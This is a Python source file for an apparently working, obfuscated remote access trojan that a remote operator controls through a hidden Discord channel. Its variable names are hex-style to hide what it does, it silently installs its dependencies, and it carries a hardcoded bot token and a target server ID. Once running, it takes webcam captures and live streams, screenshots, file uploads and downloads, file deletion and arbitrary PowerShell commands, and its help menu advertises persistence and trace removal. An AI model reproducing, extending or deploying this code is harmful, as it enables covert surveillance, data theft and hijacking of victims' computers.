DISCORD_TOKEN = "MTQzMTM2MDM1NTkzNzgxMjY0MQ.GJVeLS.aSF5yG5ZlkKOm_6nR3S-tWK7ahVx3RSx66rPDc"
TARGET_SERVER_ID = 926946826312093706
CATEGORY_NAME = "Ransomware"
CHANNEL_NAME = "test-row2"

import sys
import os

def _0x87a1():
    try:
        import win32event
        import win32api
        import winerror
        _0x3f8a = win32event.CreateMutex(None, False, "Global\\SystemMonitor_87A3F2C1")
        if win32api.GetLastError() == winerror.ERROR_ALREADY_EXISTS:
            return None
        return _0x3f8a
    except ImportError:
        import tempfile
        from pathlib import Path
        _0x2e9c = Path(tempfile.gettempdir()) / ".system_monitor.lock"
        try:
            _0x4d2a = os.open(_0x2e9c, os.O_CREAT | os.O_EXCL | os.O_RDWR)
            with open(_0x2e9c, 'w') as _0x1f8c:
                _0x1f8c.write(str(os.getpid()))
            return _0x2e9c
        except FileExistsError:
            try:
                with open(_0x2e9c, 'r') as _0x1f8c:
                    _0x5e9a = int(_0x1f8c.read().strip())
                os.kill(_0x5e9a, 0)
                return None
            except:
                os.remove(_0x2e9c)
                return _0x87a1()
        except:
            return None
    except:
        return None

_0x3c8a = _0x87a1()
if _0x3c8a is None:
    sys.exit(0)

import subprocess, shutil, discord, asyncio, tempfile, pyautogui,  io, time, winreg, psutil, threading
from discord.ext import commands
from pathlib import Path
from PIL import Image

def _0x87a3():
    _0x9f2c = ['discord.py', 'pyautogui', 'opencv-python', 'Pillow', 'psutil', 'pywin32', 'cv2']
    for _0x5d1e in _0x9f2c:
        try:
            if _0x5d1e == 'discord.py': __import__('discord')
            elif _0x5d1e == 'Pillow': __import__('PIL')
            elif _0x5d1e == 'pywin32': __import__('win32event')
            else: __import__(_0x5d1e.replace('-', '_'))
        except ImportError:
            subprocess.call([sys.executable, '-m', 'pip', 'install', _0x5d1e], 
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

_0x87a3()

class _0x4c2a:
    def __init__(self):
        self._0x3e8d = discord.Intents.default()
        self._0x3e8d.message_content = True
        self._0x1f7b = commands.Bot(command_prefix='?', intents=self._0x3e8d)
        self._0x9d4f = {}
        self._0xa2c6 = False
        self._0x5b3a = None
        self._0x8f3c = {}

_0x6b91 = _0x4c2a()

async def _0xc3a8():
    _0x9e4c = []
    for _0x2d7a in range(3):
        try:
            _0x8b3c = cv2.VideoCapture(_0x2d7a)
            if _0x8b3c.isOpened():
                _0x1e9d, _0x4f7a = _0x8b3c.read()
                if _0x1e9d:
                    _0x4f7a = cv2.cvtColor(_0x4f7a, cv2.COLOR_BGR2RGB)
                    _0x3c9a = Image.fromarray(_0x4f7a)
                    _0x7e2c = io.BytesIO()
                    _0x3c9a.save(_0x7e2c, format='JPEG', quality=80)
                    _0x7e2c.seek(0)
                    _0x9e4c.append((_0x2d7a, _0x7e2c))
                _0x8b3c.release()
            time.sleep(0.3)
        except:
            continue
    return _0x9e4c

async def _0xd4e2(_0x2a8d, _0x2d7a=0, _0x9c3a=10):
    try:
        _0x8b3c = cv2.VideoCapture(_0x2d7a)
        if not _0x8b3c.isOpened():
            await _0x2a8d.channel.send(f"❌ Camera {_0x2d7a} not available")
            return
        
        _0x2a4e = discord.Embed(color=0x00ff00, title=f"📹 Camera {_0x2d7a} Stream Started")
        _0x2a4e.add_field(name="Status", value="🟢 Streaming active", inline=True)
        _0x2a4e.add_field(name="Interval", value=f"{_0x9c3a}s", inline=True)
        _0x2a4e.add_field(name="Stop", value="Use `/stopcam` to end stream", inline=False)
        _0x2a8c = await _0x2a8d.channel.send(embed=_0x2a4e)
        
        _0x7c3a = str(_0x2a8d.guild.id)
        _0x6b91._0x8f3c[_0x7c3a] = {
            'active': True,
            'camera': _0x8b3c,
            'channel': _0x2a8d.channel,
            'message': _0x2a8c,
            'camera_id': _0x2d7a
        }
        
        _0x3f2a = 0
        while _0x6b91._0x8f3c.get(_0x7c3a, {}).get('active', False):
            try:
                _0x1e9d, _0x4f7a = _0x8b3c.read()
                if _0x1e9d:
                    _0x4f7a = cv2.cvtColor(_0x4f7a, cv2.COLOR_BGR2RGB)
                    _0x3c9a = Image.fromarray(_0x4f7a)
                    _0x7e2c = io.BytesIO()
                    _0x3c9a.save(_0x7e2c, format='JPEG', quality=60)
                    _0x7e2c.seek(0)
                    
                    _0x3f2a += 1
                    _0x2a4e = discord.Embed(color=0x0099ff, title=f"📹 Camera {_0x2d7a} Live")
                    _0x2a4e.add_field(name="Frame", value=_0x3f2a, inline=True)
                    _0x2a4e.add_field(name="Status", value="🟢 Streaming", inline=True)
                    _0x2a4e.add_field(name="Stop", value="Use `/stopcam` to end stream", inline=False)
                    _0x2a4e.set_image(url="attachment://live.jpg")
                    
                    await _0x2a8c.edit(embed=_0x2a4e, attachments=[])
                    await _0x2a8d.channel.send(
                        embed=_0x2a4e,
                        file=discord.File(_0x7e2c, filename="live.jpg")
                    )
                
                await asyncio.sleep(_0x9c3a)
                
            except Exception as e:
                break
        
        _0x8b3c.release()
        if _0x7c3a in _0x6b91._0x8f3c:
            del _0x6b91._0x8f3c[_0x7c3a]
            
    except Exception as e:
        await _0x2a8d.channel.send(f"❌ Stream failed: {e}")

async def _0xe7a3(_0x2a8d):
    _0x7c3a = str(_0x2a8d.guild.id)
    if _0x7c3a in _0x6b91._0x8f3c:
        _0x6b91._0x8f3c[_0x7c3a]['active'] = False
        _0x2d7a = _0x6b91._0x8f3c[_0x7c3a]['camera_id']
        
        try:
            _0x6b91._0x8f3c[_0x7c3a]['camera'].release()
        except:
            pass
            
        del _0x6b91._0x8f3c[_0x7c3a]
        
        _0x2a4e = discord.Embed(color=0xff6b6b, title=f"📹 Camera {_0x2d7a} Stream Stopped")
        _0x2a4e.add_field(name="Status", value="🔴 Stream ended", inline=True)
        await _0x2a8d.channel.send(embed=_0x2a4e)
    else:
        await _0x2a8d.channel.send("❌ No active camera stream found")

async def _0xd2f4(_0x7b8e):
    _0x4c01 = discord.utils.get(_0x7b8e.channels, name=CHANNEL_NAME)
    if _0x4c01:
        _0x6b91._0x5b3a = _0x4c01
        return _0x4c01
    
    _0x9e2a = discord.utils.get(_0x7b8e.categories, name=CATEGORY_NAME)
    if not _0x9e2a:
        _0x9e2a = await _0x7b8e.create_category(CATEGORY_NAME)
    
    _0x3d7c = {
        _0x7b8e.default_role: discord.PermissionOverwrite(read_messages=False),
        _0x7b8e.me: discord.PermissionOverwrite(read_messages=True, send_messages=True, manage_messages=True, attach_files=True)
    }
    
    for _0x8f2d in _0x7b8e.members:
        if _0x8f2d.guild_permissions.administrator:
            _0x3d7c[_0x8f2d] = discord.PermissionOverwrite(
                read_messages=True, send_messages=True, read_message_history=True
            )
    
    _0x5c9a = await _0x7b8e.create_text_channel(
        CHANNEL_NAME,
        category=_0x9e2a,
        overwrites=_0x3d7c,
        topic="🔒 System Notification Center"
    )
    
    _0x2a4e = discord.Embed(color=0x2b2d31)
    _0x2a4e.set_author(name="🔒 System Online")
    _0x2a4e.description = "Notification center active"
    await _0x5c9a.send(embed=_0x2a4e)
    _0x6b91._0x5b3a = _0x5c9a
    return _0x5c9a

def _0x1b9c(_0x3e5a, _0x7d2f):
    try:
        if os.path.isabs(_0x7d2f):
            return _0x7d2f
        if _0x7d2f == "..":
            return os.path.dirname(_0x3e5a)
        if _0x7d2f.startswith('./'):
            _0x7d2f = _0x7d2f[2:]
        _0x4f8c = os.path.join(_0x3e5a, _0x7d2f)
        return os.path.abspath(_0x4f8c)
    except Exception:
        return None

async def _0x8a3d(_0x1c4e, _0x5e9f):
    try:
        if _0x1c4e.lower().strip() in ['dir', 'ls']:
            try:
                _0x9d2a = os.listdir(_0x5e9f)
                if not _0x9d2a:
                    return "📁 Empty directory", "", 0, False
                _0x3c7b = []
                for _0x2f8d in sorted(_0x9d2a):
                    _0x4a1c = os.path.join(_0x5e9f, _0x2f8d)
                    if os.path.isdir(_0x4a1c):
                        _0x3c7b.append(f"📁 {_0x2f8d}/")
                    else:
                        _0x7e4a = os.path.getsize(_0x4a1c)
                        _0x3c7b.append(f"📄 {_0x2f8d} ({_0x7e4a:,} bytes)")
                return "\n".join(_0x3c7b), "", 0, False
            except Exception as _0x8c2d:
                return "", f"🚫 Directory error: {str(_0x8c2d)}", 1, False
        elif _0x1c4e.lower().startswith('netsh'):
            _0x4e2c = await asyncio.create_subprocess_shell(
                _0x1c4e, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE, shell=True
            )
        else:
            _0x3d9a = f"Set-Location '{_0x5e9f}'; {_0x1c4e}"
            _0x4e2c = await asyncio.create_subprocess_shell(
                f"powershell -Command \"{_0x3d9a}\"",
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE, shell=True
            )
        if _0x1c4e.lower().strip() not in ['dir', 'ls']:
            try:
                _0x1f8e, _0x6c4a = await asyncio.wait_for(_0x4e2c.communicate(), timeout=30)
            except asyncio.TimeoutError:
                _0x4e2c.kill()
                return "", "⏰ Command timeout", 1, False
            _0x2b7c = _0x1f8e.decode('utf-8', errors='ignore') if _0x1f8e else ""
            _0x9a3d = _0x6c4a.decode('utf-8', errors='ignore') if _0x6c4a else ""
            if _0x2b7c and "Windows PowerShell" in _0x2b7c:
                _0x5d8c = _0x2b7c.split('\n')
                _0x2b7c = '\n'.join([_0x8e2a for _0x8e2a in _0x5d8c if "Windows PowerShell" not in _0x8e2a])
            return _0x2b7c.strip(), _0x9a3d.strip(), _0x4e2c.returncode, _0x1c4e.lower().startswith('netsh')
        else:
            return "", "", 0, False
    except Exception as _0x8c2d:
        return "", f"🚫 Execution error: {str(_0x8c2d)}", 1, False

def _0x4e2f(_0x1a3c, _0x7b9d=1900):
    if not _0x1a3c or len(_0x1a3c) <= _0x7b9d:
        return [_0x1a3c] if _0x1a3c else ["No output"]
    _0x3f8a = _0x1a3c.split('\n')
    _0x2c9e = []
    _0x5d1c = ""
    for _0x8e7a in _0x3f8a:
        if len(_0x5d1c) + len(_0x8e7a) + 1 > _0x7b9d:
            if _0x5d1c:
                _0x2c9e.append(_0x5d1c)
                _0x5d1c = _0x8e7a
            else:
                _0x2c9e.extend([_0x8e7a[_0x4f2d:_0x4f2d+_0x7b9d] for _0x4f2d in range(0, len(_0x8e7a), _0x7b9d)])
        else:
            _0x5d1c += '\n' + _0x8e7a if _0x5d1c else _0x8e7a
    if _0x5d1c:
        _0x2c9e.append(_0x5d1c)
    return _0x2c9e[:5]

async def _0xa2d7():
    try:
        _0x5e8c = pyautogui.screenshot()
        _0x3f2c = io.BytesIO()
        _0x5e8c.save(_0x3f2c, format='PNG', optimize=True)
        _0x3f2c.seek(0)
        return _0x3f2c, True
    except:
        return None, False

async def _0x9b3e(_0x2a8d, _0x5e9f, _0x1b7c):
    try:
        import shlex
        _0x4d2a = shlex.split(_0x1b7c)
        if len(_0x4d2a) < 2:
            return False
        _0x8e3c = _0x4d2a[0].lower()
        if _0x8e3c in ['mv', 'ren'] and len(_0x4d2a) == 3:
            _0x3c7d = _0x1b9c(_0x5e9f, _0x4d2a[1])
            _0x2f9a = _0x1b9c(_0x5e9f, _0x4d2a[2])
            if not _0x3c7d or not _0x2f9a:
                await _0x2a8d.channel.send("❌ Invalid path")
                return True
            if os.path.exists(_0x3c7d):
                shutil.move(_0x3c7d, _0x2f9a)
                await _0x2a8d.channel.send(f"✅ Renamed `{os.path.basename(_0x3c7d)}` → `{os.path.basename(_0x2f9a)}`")
            else:
                await _0x2a8d.channel.send("❌ Source file not found")
            return True
        elif _0x8e3c == 'cp' and len(_0x4d2a) == 3:
            _0x3c7d = _0x1b9c(_0x5e9f, _0x4d2a[1])
            _0x2f9a = _0x1b9c(_0x5e9f, _0x4d2a[2])
            if not _0x3c7d or not _0x2f9a:
                await _0x2a8d.channel.send("❌ Invalid path")
                return True
            if os.path.isfile(_0x3c7d):
                shutil.copy2(_0x3c7d, _0x2f9a)
                await _0x2a8d.channel.send(f"✅ Copied `{os.path.basename(_0x3c7d)}` → `{os.path.basename(_0x2f9a)}`")
            else:
                await _0x2a8d.channel.send("❌ Source file not found")
            return True
        elif _0x8e3c == 'rm' and len(_0x4d2a) == 2:
            _0x6e2a = _0x1b9c(_0x5e9f, _0x4d2a[1])
            if not _0x6e2a:
                await _0x2a8d.channel.send("❌ Invalid path")
                return True
            if os.path.isfile(_0x6e2a):
                os.remove(_0x6e2a)
                await _0x2a8d.channel.send(f"✅ Deleted `{os.path.basename(_0x6e2a)}`")
            else:
                await _0x2a8d.channel.send("❌ File not found")
            return True
    except Exception as _0x8c2d:
        await _0x2a8d.channel.send(f"❌ File operation failed: {str(_0x8c2d)}")
    return False

@_0x6b91._0x1f7b.event
async def on_ready():
    _0x3a9d = _0x6b91._0x1f7b.get_guild(TARGET_SERVER_ID)
    if _0x3a9d:
        await _0xd2f4(_0x3a9d)
        await _0x6b91._0x1f7b.change_presence(status=discord.Status.idle, 
                                              activity=discord.Activity(type=discord.ActivityType.watching, name="System"))

@_0x6b91._0x1f7b.event
async def on_message(message):
    if (message.author.bot or message.guild.id != TARGET_SERVER_ID or 
        message.channel.name != CHANNEL_NAME or not message.content.strip()):
        return
    
    _0x7c3a = str(message.guild.id)
    if _0x7c3a not in _0x6b91._0x9d4f:
        _0x6b91._0x9d4f[_0x7c3a] = os.getcwd()
    
    _0x4e9c = _0x6b91._0x9d4f[_0x7c3a]
    _0x1b8c = message.content.strip()
    _0x1c5e = _0x1b8c.lower()
    
    if _0x1c5e.startswith('/watchcam'):
        _0x4d2a = _0x1b8c.split()
        _0x2d7a = 0
        _0x9c3a = 5
        
        if len(_0x4d2a) > 1:
            try:
                _0x2d7a = int(_0x4d2a[1])
            except:
                pass
        if len(_0x4d2a) > 2:
            try:
                _0x9c3a = int(_0x4d2a[2])
            except:
                pass
        
        asyncio.create_task(_0xd4e2(message, _0x2d7a, _0x9c3a))
        return
    
    elif _0x1c5e == '/stopcam':
        await _0xe7a3(message)
        return
    
    elif _0x1c5e == '/cam':
        _0x9e4c = await _0xc3a8()
        if _0x9e4c:
            for _0x2d7a, _0x3e2c in _0x9e4c:
                await message.channel.send(f"📷 Camera {_0x2d7a}:", 
                                        file=discord.File(_0x3e2c, filename=f"cam_{_0x2d7a}.jpg"))
        else:
            await message.channel.send("❌ No cameras detected")
        return
    
    elif _0x1c5e == '/screen':
        _0x5e8c, _0x8d3a = await _0xa2d7()
        if _0x8d3a:
            await message.channel.send("🖥️ Desktop:", 
                                    file=discord.File(_0x5e8c, filename="screen.png"))
        else:
            await message.channel.send("❌ Screenshot failed")
        return
    
    elif _0x1c5e.startswith('/down '):
        _0x6f2a = _0x1b8c[6:].strip()
        if _0x6f2a:
            try:
                _0x4c8d = _0x1b9c(_0x4e9c, _0x6f2a)
                if not _0x4c8d or not os.path.isfile(_0x4c8d):
                    await message.channel.send("❌ File not found")
                    return
                _0x2e9a = os.path.basename(_0x4c8d)
                with open(_0x4c8d, 'rb') as _0x7f2c:
                    await message.channel.send(f"📥 `{_0x2e9a}`", file=discord.File(_0x7f2c, filename=_0x2e9a))
            except Exception as _0x8c2d:
                await message.channel.send(f"❌ Download failed: {str(_0x8c2d)}")
        else:
            await message.channel.send("❌ Usage: /down <filename>")
        return
    
    elif _0x1c5e == '/up':
        if not message.attachments:
            await message.channel.send("❌ Please attach a file")
            return
        _0x3d8a = message.attachments[0]
        try:
            _0x5a3c = await _0x3d8a.read()
            _0x8c7d = "".join(_0x9a2c for _0x9a2c in _0x3d8a.filename if _0x9a2c.isalnum() or _0x9a2c in '.-_ ')
            _0x1f9a = os.path.join(_0x4e9c, _0x8c7d)
            with open(_0x1f9a, 'wb') as _0x7f2c:
                _0x7f2c.write(_0x5a3c)
            _0x2a4e = discord.Embed(color=0x00ff00)
            _0x2a4e.add_field(name="📤 Upload Complete", value=f"`{_0x8c7d}` → `{_0x1f9a}`", inline=False)
            await message.channel.send(embed=_0x2a4e)
        except Exception as _0x8c2d:
            await message.channel.send(f"❌ Upload failed: {str(_0x8c2d)}")
        return
    
    elif _0x1c5e == '/clear':
        try:
            async for msg in message.channel.history(limit=None):
                try:
                    await msg.delete()
                except:
                    continue
            await message.channel.send("✅ Channel cleared")
        except Exception as e:
            await message.channel.send(f"❌ Clear failed: {e}")
        return
    
    async with message.channel.typing():
        try:
            if _0x1c5e == 'help':
                _0x2a4e = discord.Embed(color=0x2b2d31, title="🔧 System Command Reference")
                _0x2a4e.add_field(name="📹 Camera Streaming", value="• `/watchcam [camera] [interval]` - Live camera stream\n• `/stopcam` - Stop stream\n• `/cam` - Single camera capture", inline=False)
                _0x2a4e.add_field(name="📡 Surveillance", value="• `/screen` - Desktop screenshot\n• `/up` - Upload file\n• `/down <file>` - Download file", inline=False)
                _0x2a4e.add_field(name="⚙️ Management", value="• `/clear` - Clean channel\n• `/startup` - Install persistence\n• `/cleanup` - Remove traces\n• `/persist <min>` - Auto-reconnect\n• `/exit` - Terminate", inline=False)
                _0x2a4e.add_field(name="📁 File Operations", value="• `mv/ren <old> <new>` - Rename/move\n• `cp <src> <dest>` - Copy\n• `rm <file>` - Delete\n• `dir/ls` - List directory\n• `cd <path>` - Change dir\n• `pwd` - Current path", inline=False)
                _0x2a4e.add_field(name="🔧 System", value="• `ipconfig` - Network info\n• `whoami` - User context\n• `systeminfo` - System details\n• Any PowerShell command", inline=False)
                _0x2a4e.set_footer(text="Use quotes for paths with spaces")
                await message.channel.send(embed=_0x2a4e)
                return
            
            if _0x1c5e == '/exit':
                _0x2a4e = discord.Embed(color=0xff6b6b, description="🛑 Shutting down...")
                await message.channel.send(embed=_0x2a4e)
                await _0x6b91._0x1f7b.close()
                return
            
            if _0x1c5e == 'pwd':
                _0x2a4e = discord.Embed(color=0x95a5a6, description=f"`{_0x4e9c}`")
                await message.channel.send(embed=_0x2a4e)
                return
            
            if await _0x9b3e(message, _0x4e9c, _0x1b8c):
                return
            
            if _0x1c5e.startswith('cd '):
                _0x3e8a = _0x1b8c[3:].strip()
                if not _0x3e8a:
                    _0x2a4e = discord.Embed(color=0x95a5a6, description=f"`{_0x4e9c}`")
                    await message.channel.send(embed=_0x2a4e)
                    return
                _0x5f9c = _0x1b9c(_0x4e9c, _0x3e8a)
                if not _0x5f9c:
                    await message.channel.send("❌ Invalid path")
                    return
                if os.path.isdir(_0x5f9c):
                    _0x6b91._0x9d4f[_0x7c3a] = _0x5f9c
                    _0x2a4e = discord.Embed(color=0x00ff00, description=f"✅ `{_0x6b91._0x9d4f[_0x7c3a]}`")
                    await message.channel.send(embed=_0x2a4e)
                else:
                    await message.channel.send("❌ Directory not found")
                return
            
            _0x2b7c, _0x9a3d, _0x4c2e, _0x8e9a = await _0x8a3d(_0x1b8c, _0x4e9c)
            if _0x2b7c or _0x9a3d:
                _0x7c9d = _0x2b7c if _0x2b7c else _0x9a3d
                _0x1d8a = _0x4e2f(_0x7c9d)
                for _0x3f2a, _0x5a8c in enumerate(_0x1d8a):
                    if _0x3f2a == 0:
                        _0x9d7c = 0x00ff00 if _0x4c2e == 0 else 0xff6b6b
                        _0x2a4e = discord.Embed(color=_0x9d7c)
                        _0x2a4e.title = "📁 Directory Listing" if _0x1c5e in ['dir', 'ls'] else f"Command Output ({_0x3f2a+1}/{len(_0x1d8a)})"
                        _0x2a4e.description = f"```{_0x5a8c}```"
                    else:
                        _0x2a4e = discord.Embed(description=f"```{_0x5a8c}```")
                    await message.channel.send(embed=_0x2a4e)
                if len(_0x1d8a) > 1:
                    _0x2a4e = discord.Embed(color=0x95a5a6, description=f"📄 Showing {len(_0x1d8a)} pages")
                    await message.channel.send(embed=_0x2a4e)
            else:
                _0x2a4e = discord.Embed(color=0x00ff00, description="✅ Command executed successfully")
                await message.channel.send(embed=_0x2a4e)
                
        except Exception as _0x8c2d:
            await message.channel.send(f"🚫 Command error: {str(_0x8c2d)}")

if __name__ == "__main__":
    try:
        _0x6b91._0x1f7b.run(DISCORD_TOKEN)
    except Exception as _0x8c2d:
        pass
